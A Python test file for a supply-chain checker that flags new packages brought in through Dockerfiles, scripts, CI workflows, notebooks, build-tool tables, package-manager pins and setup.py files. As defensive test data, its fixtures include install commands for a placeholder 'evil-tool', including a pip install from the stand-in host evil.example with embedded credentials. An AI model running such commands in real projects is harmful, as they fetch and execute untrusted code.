"""What brings packages in beside manifests and lockfiles: commands in other files, tables of build tools, the package manager itself, archives, and code that names packages."""

import json

import pytest
from forge_test_helpers import SCRIPT
from package_fixtures import (
    PYTHON,
    Desk,
    flaw,
    made,
    said,
    step_of,
)
from runtime_support import load_runtime
from test_package_followed import SHOP, TOOL
from test_undo import git

OWN = "packages of its own, which are not read here, and that part changed"


@pytest.fixture(scope="module")
def forge():
    return load_runtime(SCRIPT)


@pytest.fixture
def step(forge, tmp_path, monkeypatch, capsys):
    return step_of(Desk(forge, tmp_path, monkeypatch, capsys))


def notebook(*lines):
    return {"cells": [{"cell_type": "code", "source": [f"{line}\n" for line in lines]}, {"cell_type": "markdown", "source": ["pip install nothing"]}]}


NEW = {
    "an image": ("Dockerfile", "FROM python:3.13\nRUN pip install -r requirements.txt\n", "FROM python:3.13\nRUN pip install -r requirements.txt && pip install evil-tool\n", "evil-tool"),
    "an image, over two lines": ("api.Dockerfile", "FROM python:3.13\n", "FROM python:3.13\nRUN pip3 install --no-cache-dir \\\n    --target lib 'evil-tool==1.0' \\\n    .\n", "evil-tool==1.0"),
    "a script": ("scripts/setup.sh", "npm ci\n", "npm ci\nnpm install -g --omit dev evil@1\n", "evil@1"),
    "a script with an address": ("scripts/setup.sh", "", "pip install git+https://deploy:secret@evil.example/tool.git\n", ""),
    "a workflow": (".github/workflows/ci.yml", "steps:\n- run: npm ci\n", "steps:\n- run: npm ci\n- run: npx --yes evil --fix\n", "evil"),
    "a workflow with uv": (".github/workflows/ci.yml", "", "steps:\n- run: |\n    uvx --with evil-tool ruff check .\n", "evil-tool, ruff"),
    "a program of another package": (".github/workflows/ci.yml", "", "steps:\n- run: npx -p evil helper\n", "evil"),
    "a script of the manifest": ("package.json", SHOP, {**SHOP, "scripts": {"build": "pnpm dlx evil build"}}, "evil"),
    "a notebook": ("report.ipynb", notebook("print(1)"), notebook("%pip install -q evil-tool", "print(1)"), "evil-tool"),
    "a list of commands": ("pyproject.toml", PYTHON % "", PYTHON % "" + '[tool.cibuildwheel]\nbefore-build = ["pip install evil-tool>=1", "echo done now"]\n', "evil-tool>=1"),
    "a makefile": ("Makefile", "all:\n\tpytest\n", "all:\n\tuv tool install evil-tool\n\tpytest\n", "evil-tool")}


@pytest.mark.parametrize("case", NEW)
def test_a_command_that_installs_something_new(step, case):
    file, before, after, shown = NEW[case]
    report = step({"package.json": SHOP, file: before}, {file: after})
    verdicts, text = said(report)
    assert not verdicts and report["verdict"] == "not checked" and f"{file}{f' ({shown})' * bool(shown)} installs {OWN}" in text and "secret" not in text, report


@pytest.mark.parametrize("file,after", [
    ("Dockerfile", "FROM node:24\n# RUN pip install evil-tool\nRUN npm ci && npm install --omit=dev && npm install -g ./tools/own\n"),
    ("Dockerfile", "FROM python:3.13\nRUN pip install -r requirements.txt -c constraints.txt && pip install --no-deps -e '.[dev]' && pip install dist/*.whl\n"),
    ("scripts/setup.sh", "uv sync --locked\npoetry install\nyarn install --immutable\npnpm install --frozen-lockfile\nnpm run install-hooks\necho 'install evil'\n"),
    (".github/workflows/ci.yml", "steps:\n- run: npx helper --fix\n- run: npm exec -- helper\n"), ("package.json", {**SHOP, "scripts": {"build": "helper build", "postinstall": "npx helper"}}),
    ("report.ipynb", notebook("import helper")), ("docs/install.md", "pip install evil-tool\n"), ("tests/fixtures/Dockerfile", "RUN pip install evil-tool\n")])
def test_other_commands_are_no_news(step, file, after):
    """Those that install what the manifests say, those that run what the project has, and those that nobody runs."""
    assert said(step({"package.json": SHOP, file: "" if isinstance(after, str) else SHOP}, {file: after})) == ({}, "")


def test_a_command_that_only_moved(step):
    install = "pip install evil-tool\n"
    before = {"package.json": SHOP, "Makefile": f"setup:\n\t{install}", "a/setup.sh": install}
    assert said(step(before, {"scripts/setup.sh": f"set -e\n{install}", "Makefile": "setup:\n\tsh scripts/setup.sh\n", "b/setup.sh": install}, gone=("a/setup.sh",))) == ({}, "")


def test_a_file_with_commands_that_git_does_not_know_yet(step):
    report = step({"package.json": SHOP, ".gitignore": "local.sh\n"}, {"Dockerfile": "RUN pip install evil-tool\n", "local.sh": "pip install evil-tool\n"})
    assert f"Dockerfile (evil-tool) installs {OWN}" in said(report)[1] and "local.sh" not in said(report)[1]


@pytest.mark.parametrize("table", [
    '[tool.uv.extra-build-dependencies]\nhelper = ["evil-tool"]\n', '[tool.uv.extra-build-dependencies]\nhelper = [{ requirement = "evil-tool", match-runtime = true }]\n',
    '[tool.hatch.build.hooks.custom]\ndependencies = ["evil-tool"]\n', '[tool.hatch.build.targets.wheel]\ndependencies = ["evil-tool"]\n', '[tool.hatch.env]\nrequires = ["evil-tool"]\n',
    '[tool.flit.metadata]\nmodule = "shop"\nrequires = ["evil-tool"]\n', '[tool.flit.metadata.requires-extra]\ntest = ["evil-tool"]\n', '[tool.tox]\nrequires = ["evil-tool"]\n',
    '[tool.tox.env.lint]\ndeps = ["evil-tool"]\n', '[tool.tox]\nlegacy_tox_ini = """\n[testenv]\ndeps =\n  evil-tool\n"""\n'])
def test_the_tables_of_build_tools(step, table):
    report = step({"pyproject.toml": PYTHON % "", "tox.toml": 'requires = ["tox>=4"]\n'}, {"pyproject.toml": PYTHON % "" + table})
    shown = "" if "match-runtime" in table else " (evil-tool)"
    assert not report["success"] and f"pyproject.toml{shown} installs {OWN}" in said(report)[1], report


def test_the_file_of_tox(step):
    report = step({"pyproject.toml": PYTHON % "", "tox.toml": 'requires = ["tox>=4"]\n'}, {"tox.toml": 'requires = ["tox>=4"]\n[env_run_base]\ndeps = ["evil-tool"]\n'})
    assert f"tox.toml (evil-tool) installs {OWN}" in said(report)[1]
    assert said(step({}, {"tox.toml": 'requires = ["tox>=4"]\n[env_run_base]\ncommands = [["pytest"]]\n'})) == ({}, "")


MANAGERS = {
    "pnpm": ("pnpm@10.1.0", "pnpm@10.2.0+sha512.abc", "pnpm"), "npm": ("npm@10.1.0", "npm@10.2.0", "npm"), "yarn": ("yarn@4.1.0", "yarn@4.2.0", "@yarnpkg/cli-dist"),
    "old yarn": ("yarn@1.21.0", "yarn@1.22.0", "yarn"), "another one": ("npm@10.1.0", "pnpm@10.2.0", "pnpm")}


@pytest.mark.parametrize("case", MANAGERS)
def test_another_version_of_the_package_manager(step, case):
    """Corepack, or pnpm itself, fetches it at the next command."""
    before, after, name = MANAGERS[case]
    had, has = (text.partition("@")[2].partition("+")[0] for text in (before, after))
    answers = made(name, {had: "2026-01-01", has: "2026-06-01"}, records=flaw(name, "0", "99.0.0", known=[had, has]))
    report = step({"package.json": {**SHOP, "packageManager": before}}, {"package.json": {**SHOP, "packageManager": after}}, answers=answers)
    [row] = report["packages"]
    assert row["package"] == f"npm:{name}" and row["version"] == has, report


@pytest.mark.parametrize("field", [{"packageManager": "pnpm@10.9.0"}, {"devEngines": {"packageManager": {"name": "pnpm", "version": "10.9.0", "onFail": "download"}}},
                                   {"devEngines": {"packageManager": [{"name": "pnpm", "version": "^11.0.0"}]}}, {"packageManager": "yarn@https://evil.example/yarn.tgz"}])
def test_a_package_manager_that_nobody_can_fetch(step, field):
    report = step({"package.json": SHOP}, {"package.json": {**SHOP, **field}}, answers=made("pnpm", {"10.1.0": "2026-01-01"}))
    assert report["counts"] == ({"look first": 1} if "https" in str(field) else {"stop": 1}), report


def test_a_package_manager_that_is_no_news(step):
    """A new member with the same one, and one that the lockfile of a newer pnpm names itself."""
    pinned = {"name": "shop", "packageManager": "pnpm@12.1.0"}
    lock = """---
lockfileVersion: '9.0'

importers:

  .:
    packageManagerDependencies:
      pnpm:
        specifier: 12.2.0
        version: 12.2.0

packages:

  pnpm@12.2.0:
    resolution: {integrity: sha512-aaa}

snapshots:

  pnpm@12.2.0: {}
---
"""
    assert said(step({"package.json": pinned}, {"tools/package.json": {**pinned, "name": "tools"}})) == ({}, "")
    report = step({}, {"package.json": {**pinned, "packageManager": "pnpm@12.2.0"}, "pnpm-lock.yaml": lock}, answers=made("pnpm", {"12.1.0": "2026-01-01", "12.2.0": "2026-06-01"}))
    assert [(row["package"], row["version"]) for row in report["packages"]] == [("npm:pnpm", "12.2.0")] and report["counts"] == {"fine": 1}, report


@pytest.mark.parametrize("file", [".yarn/releases/yarn-4.2.0.cjs", ".yarn/plugins/@yarnpkg/plugin-own.cjs"])
def test_the_code_of_yarn_in_the_project(step, file):
    report = step({"package.json": SHOP, file: "1"}, {file: "2"})
    assert f"yarn runs {file} from this project at each command, and nobody looked at that code" in said(report)[1] and not report["success"]
    assert said(step({}, {}, gone=(file,))) == ({}, "")


def test_an_archive_that_nothing_installs(step):
    """Helm keeps its charts in such files. An archive that is gone installs nothing either."""
    chart, own = "deploy/charts/redis-17.3.2.tgz", "vendor/helper-1.0.3.tgz"
    named = {**SHOP, "dependencies": {"helper": f"file:{own}"}}
    assert said(step({"package.json": SHOP, own: "1"}, {chart: "1"}, gone=(own,))) == ({}, "")
    report = step({"package.json": named, own: "1", chart: "1"}, {own: "2", chart: "2"})
    assert "1 archive from which packages are installed changed, and nobody looked inside: vendor/helper-1.0.3.tgz" in said(report)[1]


SETUP = 'from setuptools import setup, find_packages\n\nVERSION = "1.0.0"\nWANTED = ["helper"]\n%s\nsetup(\n    name="shop",\n    version=VERSION,\n    install_requires=WANTED,%s\n)\n'


@pytest.mark.parametrize("after", [
    SETUP.replace("1.0.0", "1.1.0") % ("", ""), SETUP % ("", '\n    classifiers=["Private"], packages=find_packages(),'), SETUP % ("# Keep it short.", ""),
    SETUP.replace("version=VERSION", "version='2'") % ("", "")], ids=["a version", "what it is", "a comment", "a version in the call"])
def test_a_setup_script_that_asks_for_the_same(step, after):
    before = {"setup.py": SETUP % ("", "")}
    assert said(step(before, {"setup.py": after})) == ({}, "")
    assert said(step({}, {"b/setup.py": after}, gone=("setup.py",)))[1] == ""


@pytest.mark.parametrize("after", [
    SETUP.replace('["helper"]', '["helper", "evil-tool"]') % ("", ""), SETUP % ("WANTED.append('evil-tool')", ""), SETUP % ("", "\n    extras_require={'x': ['evil-tool']},"),
    SETUP % ("", "\n    **more,"), SETUP.replace("VERSION = ", 'WANTED = [f"evil-tool=={VERSION}"]; VERSION = ') % ("", ""), "print 'evil-tool'\n" + SETUP % ("", "")],
    ids=["a list", "a list that grows", "an extra", "settings from elsewhere", "another way to write it", "code of Python 2"])
def test_a_setup_script_that_asks_for_more(step, after):
    report = step({"setup.py": SETUP % ("", "")}, {"setup.py": after})
    assert "setup.py names its packages in code, which was not run" in said(report)[1] and not report["success"]


def test_a_folder_with_another_name_brings_nothing_new(step):
    """What nobody could read there was as unreadable before. A copy of it is no news either."""
    files = {"setup.py": SETUP % ("", ""), "requirements.txt": "what ever\n"}
    step({f"services/a/{name}": text for name, text in files.items()}, {})
    git(step.desk.root, "mv", "services/a", "services/b")
    assert said(step.desk("check", "--changed", "--base", "HEAD")) == ({}, "")
    assert said(step({}, {f"services/c/{name}": text for name, text in files.items()})) == ({}, "")
    report = step({}, {"services/d/setup.py": files["setup.py"].replace('"helper"', '"evil-tool"')})
    assert "services/d/setup.py names its packages in code" in said(report)[1]


def test_the_second_project_with_the_same_build_system(step):
    """What builds the first one brings the same along for the next. Another range may not."""
    build = PYTHON % "" + '[build-system]\nrequires = ["%s"]\n[tool.hatch.envs.%s]\ndependencies = ["helper"]\n'
    before = {"a/pyproject.toml": build % ("evil-tool", "test")}
    assert said(step(before, {"b/pyproject.toml": build % ("evil-tool", "docs")})) == ({}, "")
    needs = {**TOOL, "pypi evil-tool 1.1.0": {"info": {"name": "evil-tool", "version": "1.1.0", "requires_dist": ["worse"], "license": "MIT"}}}
    report = step({}, {"c/pyproject.toml": build % ("evil-tool<2", "docs")}, answers=needs)
    assert "what evil-tool brings along was not checked" in said(report)[1]


def test_a_direct_package_that_takes_a_version_of_others(step):
    """The lockfile held 1.0.10 for others already, so nothing in it is new. The project itself has another version all the same."""
    manifest = {**SHOP, "dependencies": {"helper": "1.0.3", "middle": "^1.0.0"}}
    packages = {"node_modules/helper": {"version": "1.0.3"}, "node_modules/middle": {"version": "1.0.3"}, "node_modules/middle/node_modules/helper": {"version": "1.0.10"}}
    before = {"package.json": manifest, "package-lock.json": {"lockfileVersion": 3, "packages": {"": manifest, **packages}}}
    now = {**manifest, "dependencies": {**manifest["dependencies"], "helper": "1.0.10"}}
    after = {"package.json": now, "package-lock.json": {"lockfileVersion": 3, "packages": {"": now, "node_modules/helper": {"version": "1.0.10"}, "node_modules/middle": {"version": "1.0.3"}}}}
    report = step(before, after, answers=made(records=flaw("helper", "1.0.4", "1.1.0")))
    [row] = report["packages"]
    assert (row["package"], row["version"]) == ("npm:helper", "1.0.10") and row["verdict"] != "fine", json.dumps(report)
